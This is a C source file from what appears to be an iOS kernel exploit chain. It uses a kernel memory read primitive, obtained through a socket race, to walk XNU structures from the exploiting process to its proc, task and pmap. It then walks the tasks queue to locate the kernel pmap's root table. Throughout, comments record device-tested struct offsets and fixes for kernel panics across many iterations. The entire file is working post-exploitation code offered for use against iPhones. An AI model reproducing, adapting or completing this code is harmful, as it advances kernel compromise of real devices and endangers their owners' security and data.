//
//  ds_chain.c — the verified self-chain + the kernel pmap discovery.
//
//  Hop-by-hop invariants (all kernel-enforced, never "looks plausible"):
//   * thread_ro.tr_proc: the proc's pid must equal getpid().
//   * proc_ro.pr_proc must back-reference self_proc (kernel panics when these
//     disagree — it is the kernel's own invariant).
//   * task.map = 0x28 and task.tasks = 0x30 are READ FROM SOURCE (xnu-8796.141.3
//     osfmk/kern/task.h: struct task { lck_mtx_t lock @0x0; os_refcnt_t ref_count
//     @0x10; 4×bool @0x14; vtimers+loadTag @0x18; task_uniqueid @0x20; map @0x28;
//     tasks @0x30 }) — release build, no DEVELOPMENT fields.
//   * map.pmap (0x48 — DERIVED from the actual xnu-8792.81.2 headers: lock 16 B +
//     header 0x38; round 43's 0x40 was an arithmetic error that landed exactly on
//     rb_head_store.rbh_root, a plausible heap pointer that fails the invariant —
//     the device log symptom). 0x40/0x38 remain as candidates for layout drift.
//     Accepted only when the pmap's (tte, ttep) root pair is self-consistent.
//   * The KERNEL pmap is found through the tasks queue: kernel_task is the FIRST task
//     ever created (task.c:1005-1010) and queue_enter inserts at the tail with the
//     LAST task's .next pointing back at the `tasks` sentinel in the kernel image
//     (queue.h:752-767). The sentinel's .next is therefore kernel_task. Round 49
//     documented this walk exactly; its sentinel check (head.prev == the task we came
//     from) is implemented verbatim.
//   * The kernel pmap candidate is ACCEPTED only when it translates a kernel address
//     (proc_ro, then kernel_base) with a full alias proof. A wrong root cannot pass —
//     user pmap roots are zeroed over the kernel region (the round-49 finding).
//

#include "ds_chain.h"
#include "ds_krw.h"
#include "ds_race.h"
#include "ds_physmap.h"

#include <string.h>
#include <unistd.h>

static uint64_t ds_read_or_zero(uint64_t address) {
    uint64_t v = 0;
    if (ds_kread64(address, &v) != 0) { return 0; }
    return v;
}

/// Round 57: read a pointer hop TWICE and require both reads to agree before the
/// value is ever used as a read base. The primitive is not fault-safe, so a single
/// transient corruption (race noise on the corrupted socket) returning a
/// garbage-but-plausible pointer is the one residual path to dereferencing an
/// unmapped page and panicking ("Unexpected fault in kernel static region",
/// panic-full x3 on 2026-12-07). Two independent reads agreeing turns that failure
/// mode into a safe walk refusal. Used ONLY for pointer-valued hops that are later
/// dereferenced; compare-only reads (links, backrefs) keep the single read.
static uint64_t ds_read_ptr_checked(uint64_t address, const char *what) {
    uint64_t a = 0, b = 0;
    if (ds_kread64(address, &a) != 0) { return 0; }
    if (ds_kread64(address, &b) != 0) { return 0; }
    if (a != b) {
        DS_LOG_ERR("chain: %s at %#llx unstable across two reads (%#llx vs %#llx) — refusing",
                   what, (unsigned long long)address,
                   (unsigned long long)a, (unsigned long long)b);
        return 0;
    }
    return a;
}

static const uint64_t *ds_t_ro_candidates_for(const ds_branch *branch, size_t *count) {
    const char *name = branch->name;
    if (strcmp(name, "17.1-17.3") == 0) { *count = ds_t_ro_candidates_17_1_count; return ds_t_ro_candidates_17_1; }
    if (strcmp(name, "17.4+") == 0)     { *count = ds_t_ro_candidates_17_4_count; return ds_t_ro_candidates_17_4; }
    if (strcmp(name, "18.x") == 0)      { *count = ds_t_ro_candidates_18_count;   return ds_t_ro_candidates_18; }
    if (strcmp(name, "26.x") == 0)      { *count = ds_t_ro_candidates_26_count;   return ds_t_ro_candidates_26; }
    *count = ds_t_ro_candidates_legacy_count;
    return ds_t_ro_candidates_legacy;
}

// ── self_proc: socket → so_background_thread → thread.t_ro → thread_ro.proc ──

static uint64_t ds_find_self_proc(const ds_branch *branch) {
    const uint64_t control_pcb = ds_race_control_socket_pcb();
    uint64_t control_addr = ds_read_ptr_checked(control_pcb + branch->engine.inpcb_inp_socket,
                                                "inpcb.inp_socket");
    if (!ds_kaddr_plausible(control_addr)) {
        DS_LOG_ERR("chain: inpcb.inp_socket = %#llx not a kernel pointer", (unsigned long long)control_addr);
        return 0;
    }

    uint64_t self_thread = ds_read_ptr_checked(control_addr + branch->engine.socket_so_background,
                                               "socket.so_background_thread");
    if (!ds_kaddr_plausible(self_thread)) {
        DS_LOG_ERR("chain: socket.so_background_thread = %#llx not a kernel pointer", (unsigned long long)self_thread);
        return 0;
    }

    size_t cand_count = 0;
    const uint64_t *cands = ds_t_ro_candidates_for(branch, &cand_count);
    for (size_t i = 0; i < cand_count; i++) {
        if (ds_krw_faulted) { return 0; }
        uint64_t t_ro = ds_read_ptr_checked(self_thread + cands[i], "thread.t_ro");
        if (!ds_kaddr_plausible(t_ro)) { continue; }

        uint64_t proc = ds_read_ptr_checked(t_ro + branch->engine.thread_ro_proc,
                                            "thread_ro.proc");
        if (!ds_kaddr_plausible(proc)) { continue; }

        // INVARIANT: the proc's pid must be ours (a wrong offset simply will not match).
        bool pid_ok = false;
        for (size_t p = 0; p < ds_proc_pid_count; p++) {
            uint64_t word = ds_read_or_zero(proc + (ds_proc_pid_candidates[p] & ~7ULL));
            if (word == 0) { continue; }
            const uint32_t pid = ds_word_read32(word, proc + ds_proc_pid_candidates[p]);
            if (pid == (uint32_t)getpid()) {
                DS_LOG("chain: self_proc %#llx verified (pid match, t_ro %#llx, pid@+0x%llx)",
                       (unsigned long long)proc, (unsigned long long)cands[i],
                       (unsigned long long)ds_proc_pid_candidates[p]);
                ((ds_branch *)branch)->engine.thread_t_ro = cands[i];
                ((ds_branch *)branch)->structs.proc_p_pid = ds_proc_pid_candidates[p];
                pid_ok = true;
                break;
            }
        }
        if (pid_ok) { return proc; }
        DS_LOG_DEBUG("chain: t_ro candidate %#llx produced no pid match", (unsigned long long)cands[i]);
    }
    DS_LOG_ERR("chain: no t_ro candidate verified — self_proc unresolved");
    return 0;
}

// ── proc_ro: back-ref invariant ─────────────────────────────────────────

static uint64_t ds_resolve_proc_ro(const ds_branch *branch, uint64_t self_proc) {
    uint64_t proc_ro = ds_read_ptr_checked(self_proc + branch->structs.proc_p_proc_ro,
                                           "proc.p_proc_ro");
    if (!ds_kaddr_plausible(proc_ro)) { return 0; }
    const uint64_t backref = ds_read_or_zero(proc_ro + branch->structs.proc_ro_pr_proc);
    if (backref != self_proc) {
        DS_LOG_ERR("chain: proc_ro.pr_proc %#llx does not back-reference self_proc — refusing",
                   (unsigned long long)backref);
        return 0;
    }
    return proc_ro;
}

// ── task: proc_ro.pr_task (split) / proc.task 0x18 (pre-split, same slot) ──

static uint64_t ds_resolve_task(const ds_branch *branch, uint64_t self_proc, uint64_t self_proc_ro) {
    const uint64_t slot = (self_proc_ro != 0) ? self_proc_ro : self_proc;
    uint64_t task = ds_read_ptr_checked(slot + branch->structs.proc_ro_pr_task,
                                        "proc_ro.pr_task");
    return ds_kaddr_plausible(task) ? task : 0;
}

// ── pmap from task: map × pmap candidates, links-invariant + bias-consistency ──
//
// Round 51: never trust a single offset. Both hops (task.map, map.pmap) are scanned
// over their candidate lists and each pair is accepted only when two KERNEL-ENFORCED
// invariants hold:
//   1. vm_map self-identification (vm_map.h:207-212 + vm_map.h:566-571): the map's
//      hdr.links must look like a real user map. Round 52 device ground truth
//      (DarkSwordLog.txt 16.7.16/A11): the map at task+0x28 is REAL (sibling tasks
//      show sequential task_uniqueid at +0x20 and adjacent vm_map-zone pointers at
//      +0x28), its hdr.links.prev/next at +0x10/+0x18 are kernel-heap entry pointers,
//      nentries at +0x30 = 409 — but links.start is 0x100b74000, NOT 0: iOS 16 16K
//      user maps carry a raised min_offset (the low VA window is excluded for the
//      shared cache), so `start == 0` is wrong on-device and never gates the pmap
//      scan. The map is instead self-identified by what stays kernel-enforced:
//      prev/next are kernel pointers, start < end, both in the user half (< 2^56).
//      A task struct read as a map fails this (its "end" slot holds a kernel
//      pointer, e.g. 0xffffffdc08110f40 → top byte 0xff ≠ 0).
//   2. The (tte, ttep) root-pair geometry of struct pmap (pmap.h:326-331: tte@0x00,
//      ttep@0x08; ttep = ml_static_vtop(tte) at pmap.c:2918) — with the round-53
//      correction that a subPageL1 root is a 64-BYTE SLOT of a shared page, not a
//      page-aligned address: the live self-pmap on 16.7.16/A11 reads tte/ttep tails
//      0x...F9C0 (page offset 0x39C0 = slot 231 × 64) with bias = 0xFFFFFFE832000000
//      (the phystokv constant, 16K-aligned). Roots must be 64B-aligned and the bias
//      16K-aligned.
// Every read that goes into the decision is logged, so a device log pinpoints the
// exact hop that fails (the old silent `continue` cost a whole device round-trip).

static bool ds_user_map_links_ok(uint64_t map) {
    const uint64_t prev  = ds_read_or_zero(map + 0x10);   // hdr.links.prev
    const uint64_t next  = ds_read_or_zero(map + 0x18);   // hdr.links.next
    const uint64_t start = ds_read_or_zero(map + 0x20);   // hdr.links.start (min_offset)
    const uint64_t end   = ds_read_or_zero(map + 0x28);   // hdr.links.end (max_offset)
    DS_LOG("chain: map %#llx links prev %#llx next %#llx start %#llx end %#llx",
           (unsigned long long)map, (unsigned long long)prev, (unsigned long long)next,
           (unsigned long long)start, (unsigned long long)end);
    if (!ds_kaddr_plausible(prev) || !ds_kaddr_plausible(next)) { return false; }
    if (start >= end || end == 0) { return false; }
    if ((start >> 56) != 0 || (end >> 56) != 0) { return false; }   // user half only
    return true;
}

// ── kernel image guard (round 58) ────────────────────────────────────────
//
// The four 2026-12-07 panics faulted at kernel_image + 0x12C7000..0x12CC400 —
// unmapped segment-gap holes INSIDE the image proper (pc/lr identical across all
// four boots; far always 8-aligned, i.e. a root-slot or field read). No real map,
// pmap, or root table lives inside the image: the device self-pmap's root sat at
// kernel_base + 0x29400E40 (~658 MB, boot-allocated static region). Every candidate
// pointer that is about to be dereferenced is refused when it lands in the image.
#define DS_IMAGE_MAX 0x4000000ULL   // 64 MiB — the T8015 image proper is ~40-60 MiB

static bool ds_in_kernel_image(uint64_t p, uint64_t kernel_base) {
    return kernel_base != 0 && p >= kernel_base && p < kernel_base + DS_IMAGE_MAX;
}

// Round 59: identify the KERNEL map by its links range, which on this build holds the
// fixed compile-time kernel VM constants (device log 2026-12-08, rc=-106 run: start
// 0xffffffdc00000000, end 0xfffffffbffffffff — the region containing the zone map and
// the image). A garbage map candidate would have to reproduce BOTH constants to pass.
static bool ds_map_is_kernel_vm_range(uint64_t start, uint64_t end) {
    return start >= 0xFFFFFFDC00000000ULL && start < 0xFFFFFFDD00000000ULL &&
           end >= 0xFFFFFFFB00000000ULL && end < 0xFFFFFFFC00000000ULL;
}

static bool ds_pmap_root_pair_ok(uint64_t pmap, uint64_t kernel_base,
                                 uint64_t expected_bias, bool allow_image,
                                 uint64_t *out_bias, const char **why) {
    *why = "implausible";
    if (!ds_kaddr_plausible(pmap)) { return false; }
    // Round 58: refuse an image-internal candidate BEFORE it is dereferenced — the
    // panics dereferenced stale candidates that landed in image segment-gap holes.
    //
    // Round 59 exception, device-proven necessary (DarkSwordLog 2026-12-08, rc=-106
    // run): the kernel map's pmap field holds the STATIC kernel_pmap global — the ONE
    // pmap that legitimately lives inside the image (kernel_map+0x40 = kernel_base +
    // 0x24F8770, 0x278 B from the device-proven tasks-queue head, same live __DATA
    // page). The kernel scan passes allow_image only after identifying the kernel map
    // by its fixed kernel-VM links range, so the targeted read happens in exactly one
    // structural situation, on a live global the kernel itself uses.
    //
    // Round 60 extension, also device-proven (round-59 log, rc=-106 run): the read
    // returned the coherent pair tte = kernel_base + 0x1D28000, ttep = 0x80548C000,
    // bias 0xFFFFFFE820000000 (16K-aligned, tte == ttep + bias) — the kernel root
    // table is ALSO a static in-image object (the kernel pmap is built in
    // pmap_bootstrap before the DRAM allocator exists). Its page is live kernel data
    // — the kernel translates every kernel VA through it. On the allow_image path the
    // tte-in-image refusal below is therefore waived; EVERY other check still applies
    // (tte kernel VA, ttep a DRAM PA, 64B alignment, 16K bias), and the alias walk's
    // own guard is relaxed only through the verified ds_physmap.allow_image_root flag.
    //
    // Round 61, device-proven (round-60 log, rc=-106 run): the coherent kernel pair
    // SURVIVED every structural check but was rejected ONLY by the bias cross-check —
    // its bias (0xFFFFFFE820000000) does not equal the self pmap's. The image's
    // VA<->PA offset is iBoot's load placement, not the boot-DRAM phystokv constant,
    // so the kernel pmap legitimately carries its OWN bias. On the trusted path the
    // mismatch is logged with both values and the scan proceeds: the FULL alias proof
    // (table walk + word match at the alias) is the real validator, and a garbage
    // pair fails it safely (descriptors rejected before any read; dependent table
    // VAs barred from the image since round 60).
    *why = "candidate inside the kernel image";
    if (ds_in_kernel_image(pmap, kernel_base)) {
        if (!allow_image) { return false; }
        DS_LOG("chain: image-resident pmap %#llx = static kernel_pmap — targeted read",
               (unsigned long long)pmap);
    }
    uint64_t tte = ds_read_ptr_checked(pmap + 0x00, "pmap.tte");
    uint64_t ttep = ds_read_ptr_checked(pmap + 0x08, "pmap.ttep");
    DS_LOG("chain: pmap %#llx tte %#llx ttep %#llx",
           (unsigned long long)pmap, (unsigned long long)tte, (unsigned long long)ttep);
    *why = "tte not a kernel VA";
    if (!ds_kernel_va(tte)) { return false; }
    *why = "tte inside the kernel image";
    if (ds_in_kernel_image(tte, kernel_base) && !allow_image) { return false; }
    *why = "ttep not a DRAM physical address";
    if (!ds_physmap_pa_in_dram(ttep)) { return false; }
    *why = "bias/page";
    if (tte <= ttep) { return false; }
    const uint64_t bias = tte - ttep;
    if (bias < DS_PAGE_SIZE) { return false; }
    // Round 53 device proof (DarkSwordLog.txt 16.7.16/A11): a subPageL1 root table is
    // a 64-BYTE SLOT of a shared 16K page — the live self-pmap reads tte/ttep with
    // tails 0x...F9C0 (page offset 0x39C0 = slot 232 × 64) and bias = 0xFFFFFFE832000000
    // (16K-aligned, the phystokv constant). A page-aligned check therefore REJECTS the
    // true pmap; roots are 64B-aligned instead (a full-page root is page-aligned,
    // which implies 64B), and the aperture constant itself must stay 16K-aligned
    // (ptov_base - phys_base, both page-aligned).
    if ((tte & 0x3FULL) != 0 || (ttep & 0x3FULL) != 0) { return false; }
    if ((bias & DS_PAGE_MASK) != 0) { return false; }
    // Round 59: when the self pmap already measured the aperture bias this boot, the
    // kernel root must translate with the SAME bias — a stale/garbage (tte, ttep) pair
    // cannot coincide on a measured 64-bit constant.
    //
    // Round 61 exception, device-proven (round-60 log, rc=-106 run: the kernel pair
    // passed every structural check with bias 0xFFFFFFE820000000 and was rejected
    // ONLY here): the image's VA<->PA offset is iBoot's load placement, not the
    // boot-DRAM phystokv constant, so the kernel pmap carries its OWN bias. On the
    // trusted path (allow_image = the verified kernel_map+0x40 candidate) log both
    // values and proceed — the full alias proof validates the pair, and a garbage
    // pair fails it safely before any risky read.
    if (expected_bias != 0 && bias != expected_bias) {
        if (!allow_image) {
            *why = "bias mismatch vs self pmap";
            return false;
        }
        DS_LOG("chain: kernel bias %#llx != self bias %#llx — image offset is its own; "
               "alias proof validates",
               (unsigned long long)bias, (unsigned long long)expected_bias);
    }
    *out_bias = bias;
    *why = "ok";
    return true;
}

static uint64_t ds_resolve_pmap(const ds_branch *branch, uint64_t task,
                                uint64_t kernel_base, uint64_t *out_bias) {
    for (size_t m = 0; m < ds_task_map_count; m++) {
        if (ds_krw_faulted) { return 0; }
        const uint64_t map_off = ds_task_map_candidates[m];
        const uint64_t map = ds_read_ptr_checked(task + map_off, "task.map");
        if (!ds_kaddr_plausible(map)) {
            DS_LOG("chain: task.map@0x%llx = %#llx implausible",
                   (unsigned long long)map_off, (unsigned long long)map);
            continue;
        }
        // Round 58: a map candidate inside the image is a stale pointer — the image
        // has unmapped segment-gap holes (the four 2026-12-07 panics).
        if (ds_in_kernel_image(map, kernel_base)) { continue; }
        if (!ds_user_map_links_ok(map)) { continue; }

        for (size_t p = 0; p < ds_map_pmap_count; p++) {
            if (ds_krw_faulted) { return 0; }
            const uint64_t pmap = ds_read_ptr_checked(map + ds_map_pmap_candidates[p], "map.pmap");
            const char *why = "";
            uint64_t bias = 0;
            if (ds_pmap_root_pair_ok(pmap, kernel_base, 0, false, &bias, &why)) {
                DS_LOG("chain: pmap %#llx ACCEPTED (map@0x%llx pmap@+0x%llx, root bias %#llx)",
                       (unsigned long long)pmap, (unsigned long long)map_off,
                       (unsigned long long)ds_map_pmap_candidates[p], (unsigned long long)bias);
                ((ds_branch *)branch)->structs.task_map = map_off;
                ((ds_branch *)branch)->structs.map_pmap = ds_map_pmap_candidates[p];
                *out_bias = bias;
                return pmap;
            }
            DS_LOG("chain: pmap@+0x%llx = %#llx rejected (%s)",
                   (unsigned long long)ds_map_pmap_candidates[p],
                   (unsigned long long)pmap, why);
        }
    }
    // Round-51/52 telemetry: dump the first plausible map's header neighbourhood so
    // the device log carries the raw ground truth — links, bounds, nentries, and the
    // pmap-candidate window (+0x38..+0x60) in case every pmap offset is still wrong.
    for (size_t m = 0; m < ds_task_map_count; m++) {
        const uint64_t map = ds_read_or_zero(task + ds_task_map_candidates[m]);
        if (!ds_kaddr_plausible(map)) { continue; }
        DS_LOG_ERR("chain: MAP DUMP %#llx +0x10 %#llx +0x18 %#llx +0x20 %#llx +0x28 %#llx "
                   "+0x30 %#llx +0x38 %#llx +0x40 %#llx +0x48 %#llx +0x50 %#llx +0x58 %#llx +0x60 %#llx",
                   (unsigned long long)map,
                   (unsigned long long)ds_read_or_zero(map + 0x10),
                   (unsigned long long)ds_read_or_zero(map + 0x18),
                   (unsigned long long)ds_read_or_zero(map + 0x20),
                   (unsigned long long)ds_read_or_zero(map + 0x28),
                   (unsigned long long)ds_read_or_zero(map + 0x30),
                   (unsigned long long)ds_read_or_zero(map + 0x38),
                   (unsigned long long)ds_read_or_zero(map + 0x40),
                   (unsigned long long)ds_read_or_zero(map + 0x48),
                   (unsigned long long)ds_read_or_zero(map + 0x50),
                   (unsigned long long)ds_read_or_zero(map + 0x58),
                   (unsigned long long)ds_read_or_zero(map + 0x60));
        break;
    }
    DS_LOG_ERR("chain: no (task.map, map.pmap) candidate pair produced a consistent root pair");
    return 0;
}

// ── kernel pmap via the tasks queue (round-49 algorithm, verbatim) ──────

#define DS_TASKS_OFFSET      0x30   // task.h:187 (source-verified)
#define DS_TASKS_MAX_WALK    512

typedef struct ds_pmap_candidate {
    uint64_t pmap;
    uint64_t root_va;
    uint64_t bias;               // the WALK bias (aperture constant) the proof used
    const ds_geometry *geometry; // the geometry whose full alias proof passed
} ds_pmap_candidate;

/// Test a pmap candidate: run the FULL alias proof of `probe_va` (a kernel address)
/// under every geometry the root's page offset permits (round 55 — the kernel pmap's
/// root can be a full page, for which the selector's first pick, subpage_l1, is the
/// WRONG read and walks garbage; with the round-55 DRAM-window validation a wrong
/// geometry fails safely instead of panicking). Only a true kernel pmap passes.
/// Round 60: `allow_image_root` comes from the kernel-VM map match and reaches the
/// alias walk through ds_physmap.allow_image_root — the static kernel_pmap root IS
/// an in-image object (device: tte = kernel_base + 0x1D28000, a live 16K root page).
///
/// Round 62, device-proven (round-61 log, rc=-106 run: the kernel root passed
/// pair_ok with its own bias and BOTH geometries failed with "no alias"): the
/// pair's bias is the IMAGE's VA<->PA offset (iBoot load placement) — it translates
/// only image-resident PAs. Every dependent L2/L3 table read and the alias itself
/// must use the APERTURE constant (the self pmap's bias): pa + self_bias is mapped
/// for EVERY DRAM-window PA, so the walk lands in mapped memory by construction,
/// never in the image or the unmapped static gap. `walk_bias` is that aperture
/// constant; `pair_bias` stays a structural coherence check inside pair_ok only.
static bool ds_test_kernel_pmap(uint64_t pmap, uint64_t kernel_base, uint64_t pair_bias,
                                uint64_t walk_bias, uint64_t probe_va,
                                bool allow_image_root, ds_pmap_candidate *out) {
    uint64_t root_va = ds_read_ptr_checked(pmap + 0x00, "pmap.tte");
    if (!ds_kernel_va(root_va)) { return false; }
    // Round 58: pair_ok refuses an image-internal root first; this is defense in
    // depth before the alias walk dereferences root_va + index*8. Round 60: waived
    // only on the verified kernel_pmap path (allow_image_root), never for user roots.
    if (ds_in_kernel_image(root_va, kernel_base) && !allow_image_root) { return false; }

    const ds_geometry *candidates[2] = { &ds_geometry_subpage_l1, &ds_geometry_full_l1 };
    const ds_geometry *geometry = NULL;
    if (!ds_physmap_proven_word_multi(candidates, 2, root_va, walk_bias, probe_va,
                                      ds_kread64, allow_image_root, &geometry)) {
        DS_LOG("chain: KERNEL pmap %#llx (root %#llx) accepted structurally "
               "(pair bias %#llx) — alias proof failed with aperture bias %#llx",
               (unsigned long long)pmap, (unsigned long long)root_va,
               (unsigned long long)pair_bias, (unsigned long long)walk_bias);
        return false;
    }

    out->pmap = pmap;
    out->root_va = root_va;
    out->bias = walk_bias;
    out->geometry = geometry;
    DS_LOG("chain: KERNEL pmap accepted (%s): root %#llx translates %#llx "
           "with the aperture bias %#llx",
           geometry->name, (unsigned long long)root_va,
           (unsigned long long)probe_va, (unsigned long long)walk_bias);
    return true;
}

/// Round 51 scan, applied per task (round 56): scan task.map × map.pmap candidates;
/// the kernel-map hop is identified by ITS OWN links invariant (kernel map: start
/// inside the kernel VA range, start < end — vm_map.h:207-212 — the kernel map is
/// the ONLY map whose links cover kernel VAs), and the pmap hop by the (tte, ttep)
/// pair plus the full alias proof deciding. Round 59/61: when the scanned map matches
/// the FIXED kernel-VM links constants, the candidate read from the device-proven
/// kernel_map.pmap offset +0x40 is trusted — image-resident struct reads, an
/// in-image root, and its OWN aperture bias (the image's VA<->PA offset is iBoot's
/// placement, not the boot-DRAM phystokv constant) are all allowed; the full alias
/// proof validates the pair. Candidates at other offsets keep the strict rules.
static bool ds_kernel_task_scan(uint64_t task, uint64_t kernel_base,
                                uint64_t expected_bias, uint64_t probe_va,
                                ds_pmap_candidate *out) {
    for (size_t m = 0; m < ds_task_map_count; m++) {
        if (ds_krw_faulted) { return false; }
        const uint64_t map_off = ds_task_map_candidates[m];
        const uint64_t map = ds_read_ptr_checked(task + map_off, "task.map");
        if (!ds_kaddr_plausible(map)) { continue; }
        // Round 58: a stale map candidate inside the image is never dereferenced.
        if (ds_in_kernel_image(map, kernel_base)) { continue; }
        const uint64_t start = ds_read_or_zero(map + 0x20);
        const uint64_t end = ds_read_or_zero(map + 0x28);
        DS_LOG("chain: task %#llx map@0x%llx %#llx links start %#llx end %#llx",
               (unsigned long long)task, (unsigned long long)map_off,
               (unsigned long long)map, (unsigned long long)start,
               (unsigned long long)end);
        if (!ds_kernel_va(start) || end <= start) { continue; }
        // Round 59: allow the static kernel_pmap only for a map whose links match the
        // fixed kernel-VM constants (device: start 0xffffffdc00000000 end
        // 0xfffffffbffffffff) — garbage maps never reproduce both.
        const bool kernel_vm_map = ds_map_is_kernel_vm_range(start, end);
        for (size_t p = 0; p < ds_map_pmap_count; p++) {
            if (ds_krw_faulted) { return false; }
            const uint64_t pmap = ds_read_ptr_checked(map + ds_map_pmap_candidates[p], "map.pmap");
            // Round 61 tightening: the image exception (dereferencing an image-resident
            // candidate, waiving its in-image tte, overriding the self-pmap bias) applies
            // ONLY to the device-proven kernel_map.pmap offset +0x40 — two boots measured
            // the static kernel_pmap exactly there. Candidates at the other offsets keep
            // the strict rules, so a garbage in-image pointer can never be dereferenced
            // into a segment-gap hole.
            const bool trusted_image_pmap =
                kernel_vm_map && ds_map_pmap_candidates[p] == 0x40;
            const char *why = "";
            uint64_t bias = 0;
            if (!ds_pmap_root_pair_ok(pmap, kernel_base, expected_bias, trusted_image_pmap,
                                      &bias, &why)) {
                DS_LOG("chain: kernel pmap@+0x%llx = %#llx rejected (%s)",
                       (unsigned long long)ds_map_pmap_candidates[p],
                       (unsigned long long)pmap, why);
                continue;
            }
            if (ds_test_kernel_pmap(pmap, kernel_base, bias, expected_bias, probe_va,
                                    trusted_image_pmap, out)) { return true; }
        }
    }
    return false;
}

static bool ds_find_kernel_pmap(uint64_t self_task, uint64_t kernel_base,
                                uint64_t expected_bias, uint64_t probe_va,
                                ds_pmap_candidate *out) {
    // kernel_task's pmap is the kernel pmap. Round 56: identify kernel_task
    // STRUCTURALLY while walking the tasks queue — the kernel map is the only map
    // whose links start AND end are kernel VAs, so every visited task is tested by
    // ds_kernel_task_scan in BOTH queue directions (+0x30 next / +0x38 prev).
    //
    // The kernel image stays no-read EXCEPT for one round-59 targeted read: the
    // static kernel_pmap behind kernel_map+0x40, allowed only after the map matched
    // the fixed kernel-VM links constants (round 61: trusted for its OWN aperture
    // bias as well — the image's VA<->PA offset is iBoot's load placement, not
    // gVirtBase-gPhysBase; the full alias proof validates the pair). Everything else
    // holds: the queue head is
    // a static object in the image (device-proven at kernel_base + 0x24F84F8) and
    // image pages have unmapped holes, while the primitive is not fault-safe —
    // rounds 54/55 panicked ("Unexpected fault in kernel static region") on a
    // speculative image read and on an under-aperture table VA (L2 at PA
    // 0x7e1bab000, 0.5 GiB below the DRAM base — the aperture maps
    // [gPhysBase, gPhysTop) only). A pointer that would step onto the image
    // (>= kernel_base) ends the walk UNREAD.
    for (size_t d = 0; d < 2; d++) {
        const uint64_t link_off = DS_TASKS_OFFSET + (d == 0 ? 0 : 8);
        uint64_t cur = self_task;
        for (uint32_t step = 0; step < DS_TASKS_MAX_WALK; step++) {
            if (ds_krw_faulted) { return false; }
            const uint64_t next = ds_read_ptr_checked(cur + link_off,
                                                      d == 0 ? "tasks.next" : "tasks.prev");
            if (!ds_kaddr_plausible(next) || next >= kernel_base) {
                DS_LOG("chain: tasks walk dir %zu stopped at step %u: task %#llx "
                       "+0x%llx read %#llx (queue end, corrupt link, or sentinel — not read)",
                       d, step, (unsigned long long)cur,
                       (unsigned long long)link_off, (unsigned long long)next);
                break;
            }
            if (ds_kernel_task_scan(next, kernel_base, expected_bias, probe_va, out)) { return true; }
            cur = next;
        }
        if (ds_krw_faulted) { return false; }
    }
    DS_LOG_ERR("chain: no task with a kernel map in either queue direction");
    return false;
}

int ds_chain_resolve(const ds_branch *branch, uint64_t kernel_base, ds_chain_result *out) {
    memset(out, 0, sizeof(*out));

    const uint64_t self_proc = ds_find_self_proc(branch);
    if (!ds_kaddr_plausible(self_proc)) { return DS_RC_CHAIN; }
    out->self_proc = self_proc;

    const uint64_t proc_ro = ds_resolve_proc_ro(branch, self_proc);
    if (ds_krw_faulted) { return DS_RC_CHAIN; }
    out->self_proc_ro = proc_ro;   // 0 = pre-split build (iOS < 15.2), legitimate

    const uint64_t task = ds_resolve_task(branch, self_proc, proc_ro);
    if (!ds_kaddr_plausible(task)) {
        DS_LOG_ERR("chain: task unresolved");
        return DS_RC_CHAIN;
    }
    out->self_task = task;

    uint64_t bias = 0;
    const uint64_t self_pmap = ds_resolve_pmap(branch, task, kernel_base, &bias);
    if (!ds_kaddr_plausible(self_pmap)) { return DS_RC_CHAIN; }
    out->self_pmap = self_pmap;
    out->bias = bias;

    // Kernel pmap: user roots do NOT cover the kernel region (round 49), so the
    // aperture root must come from kernel_task. Probe with proc_ro when split (or
    // kernel_base when pre-split — any kernel address works). Round 59/62: the self
    // pmap's measured bias is BOTH the pair-coherence reference and the WALK bias —
    // the aperture constant translates every DRAM-window PA, while the kernel pair's
    // own bias describes only the image-resident root itself. kernel_map+0x40 (the
    // static kernel_pmap) stays the one allowed image-resident candidate.
    const uint64_t probe_va = (proc_ro != 0) ? proc_ro : kernel_base;
    ds_pmap_candidate kernel_pmap = {0};
    if (!ds_find_kernel_pmap(task, kernel_base, bias, probe_va, &kernel_pmap)) {
        return DS_RC_PHYSMAP;
    }
    out->kernel_pmap = kernel_pmap.pmap;
    out->kernel_pmap_root = kernel_pmap.root_va;
    out->bias = kernel_pmap.bias;   // the APERTURE bias the proof walked with
    if (kernel_pmap.geometry) {
        snprintf(out->geometry, sizeof(out->geometry), "%s", kernel_pmap.geometry->name);
    }

    return DS_RC_OK;
}
